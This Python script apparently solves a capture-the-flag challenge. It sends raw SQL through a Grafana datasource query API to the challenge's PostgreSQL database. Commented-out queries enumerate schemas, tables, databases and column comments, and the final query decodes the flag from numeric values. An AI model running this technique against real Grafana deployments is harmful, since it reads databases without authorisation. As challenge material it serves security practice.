import requests

url = "https://grcukpdpzlph3h2pwkvtlwneva-3000-grafasaurus.challenge.cscg.live/api/ds/query"

# Câu lệnh SQL để xem tất cả các bảng
# sql_query = "SELECT * FROM clades WHERE description LIKE '%dach2026%' OR name LIKE '%dach2026%'"
# sql_query = "SELECT * FROM eras WHERE name LIKE '%dach2026%'"
# sql_query = "SELECT name, description FROM dinosaurs"
# sql_query = "SELECT * FROM fossil_statistics WHERE CAST(fossil_statistics AS TEXT) LIKE '%dach2026%'"
# sql_query = "SELECT DISTINCT table_schema FROM information_schema.tables"
# sql_query = "SELECT table_name FROM information_schema.tables WHERE table_schema = 'TÊN_SCHEMA_MỚI'"
# sql_query = "SELECT * FROM annotation"
# sql_query = "SELECT * FROM dashboard"
# sql_query = """
# SELECT 
#     cols.table_name, 
#     cols.column_name, 
#     (SELECT pg_catalog.col_description(c.oid, cols.ordinal_position::int) 
#      FROM pg_catalog.pg_class c 
#      WHERE c.relname = cols.table_name AND c.relkind = 'r') as column_comment
# FROM 
#     information_schema.columns cols
# WHERE 
#     cols.table_schema = 'public';
# """

# sql_query = "SELECT * FROM fossil_statistics WHERE last_major_discovery_year = 2026"
# sql_query = "SELECT * FROM eras"
# sql_query = "SELECT * FROM fossil_statistics t WHERE t::text LIKE '%dach%'"
# sql_query = "SELECT * FROM dinosaurs t WHERE t::text LIKE '%dach%'"
# sql_query = "SELECT DISTINCT countries_found FROM fossil_statistics"
# sql_query = "SELECT nspname FROM pg_namespace"
# sql_query = "SELECT table_name FROM information_schema.tables WHERE table_schema = 'pg_toast'"
# sql_query = "SELECT obj_description(oid) FROM pg_class WHERE relkind = 'r' AND relname IN ('clades', 'dinosaurs', 'eras', 'diets', 'fossil_statistics')"
# sql_query = "SELECT description FROM pg_description WHERE description LIKE '%dach%'"
# sql_query = "SELECT current_database()"
# sql_query = "SELECT table_name, table_schema FROM information_schema.columns WHERE column_name LIKE '%name%' OR table_name LIKE '%countr%'"
# sql_query = "SELECT fossil_id, countries_found, completeness_percent, known_specimens FROM fossil_statistics ORDER BY countries_found ASC"
# sql_query = """
# SELECT schemaname, tablename 
# FROM pg_catalog.pg_tables 
# WHERE schemaname NOT IN ('pg_catalog', 'information_schema')
# """

# sql_query = "SELECT datname FROM pg_database"

# sql_query = """
# SELECT 
#     last_major_discovery_year, 
#     ROUND(AVG(completeness_percent)) as ascii_code 
# FROM 
#     fossil_statistics 
# GROUP BY 
#     last_major_discovery_year 
# ORDER BY 
#     last_major_discovery_year ASC
# """

# sql_query = "SELECT known_specimens FROM fossil_statistics ORDER BY fossil_id ASC LIMIT 100"
# sql_query = "SELECT known_specimens FROM fossil_statistics ORDER BY dinosaur_id ASC LIMIT 60"

# sql_query = """
#     SELECT 
#         d.dinosaur_id, 
#         d.name, 
#         d.aggression_index, 
#         d.intelligence_index, 
#         f.known_specimens 
#     FROM dinosaurs d 
#     JOIN fossil_statistics f ON d.dinosaur_id = f.dinosaur_id 
#     ORDER BY d.dinosaur_id ASC 
#     LIMIT 60
# """

# sql_query = "SELECT name, description FROM clades ORDER BY clade_id ASC"

sql_query = """
SELECT 
    last_major_discovery_year, 
    MIN(known_specimens) as flag_part 
FROM 
    fossil_statistics 
GROUP BY 
    last_major_discovery_year 
ORDER BY 
    last_major_discovery_year ASC
"""

payload = {
    "queries": [
        {
            "refId": "A",
            "datasource": {
                "uid": "P44368ADAD746BC27",
                "type": "grafana-postgresql-datasource"
            },
            "rawSql": sql_query,
            "format": "table"
        }
    ],
    "from": "now-1h",
    "to": "now"
}

response = requests.post(url, json=payload)

if response.status_code == 200:
    print(response.text)
    # Parse the response to extract known_specimens values
    data = response.json()
    results = response.json()['results']['A']['frames'][0]['data']['values'][1]
    flag = "".join([chr(int(x)) for x in results])
    print(f"Flag: {flag}")
else:
    print(f"Lỗi rồi! Status code: {response.status_code}")
    print(response.text)
    
# Xem tùy chỉnh và các biến môi trường của Organization
# url = "https://grcukpdpzlph3h2pwkvtlwneva-3000-grafasaurus.challenge.cscg.live/api/org"
# print(requests.get(url).text)